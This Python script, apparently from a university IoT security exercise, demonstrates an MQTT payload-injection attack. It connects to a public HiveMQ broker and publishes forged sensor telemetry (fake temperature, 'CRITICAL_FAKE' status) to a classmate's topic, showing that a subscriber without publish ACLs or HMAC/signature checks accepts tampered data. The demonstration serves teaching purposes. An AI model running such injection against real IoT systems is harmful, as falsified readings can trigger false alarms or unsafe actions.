"""Ataque à Integridade — Injeção / Adulteração de Payload no tópico legítimo.

Demonstra que, sem autenticação/ACL de publicação no broker e sem verificação
criptográfica (HMAC-SHA256 ou assinatura digital) no payload, um atacante consegue
publicar dados falsificados diretamente no tópico da vítima e o Subscriber os aceita
como legítimos.
"""

from datetime import datetime, timezone
import argparse
import json
import uuid

import paho.mqtt.client as mqtt

BROKER = "broker.hivemq.com"
PORTA = 1883
TOPICO_ALVO = "inteli/m8/s7/dupla-debora-mariana/telemetria"


def agora_iso() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def main() -> None:
    parser = argparse.ArgumentParser(description="Ataque MQTT à Integridade (Injeção de Payload)")
    parser.add_argument("--broker", default=BROKER, help="Endereço do broker MQTT")
    parser.add_argument("--porta", type=int, default=PORTA, help="Porta TCP do broker")
    parser.add_argument("--topico", default=TOPICO_ALVO, help="Tópico alvo da vítima")
    parser.add_argument(
        "--client-id",
        default=f"atk-injetor-{uuid.uuid4().hex[:6]}",
        help="Client ID do agente atacante",
    )
    parser.add_argument("--temp", type=float, default=99.9, help="Temperatura falsa a injetar")
    parser.add_argument("--status", default="CRITICAL_FAKE", help="Status falso a injetar")
    args = parser.parse_args()

    payload_adulterado = {
        "device_id": "sensor-01",
        "temperatura_c": args.temp,
        "status": args.status,
        "timestamp": agora_iso(),
    }
    payload_str = json.dumps(payload_adulterado, ensure_ascii=False)

    atacante = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=args.client_id)
    atacante.connect(args.broker, args.porta, keepalive=60)
    atacante.loop_start()

    print(
        f"[{agora_iso()}] [ATACANTE-INT] Conectado a {args.broker}:{args.porta} "
        f"| client_id={args.client_id}",
        flush=True,
    )
    info = atacante.publish(args.topico, payload_str, qos=1)
    info.wait_for_publish()
    print(
        f"[{agora_iso()}] [ATACANTE-INT] Payload adulterado publicado em '{args.topico}' (mid={info.mid}):",
        flush=True,
    )
    print(f"    {payload_str}", flush=True)

    atacante.loop_stop()
    atacante.disconnect()


if __name__ == "__main__":
    main()
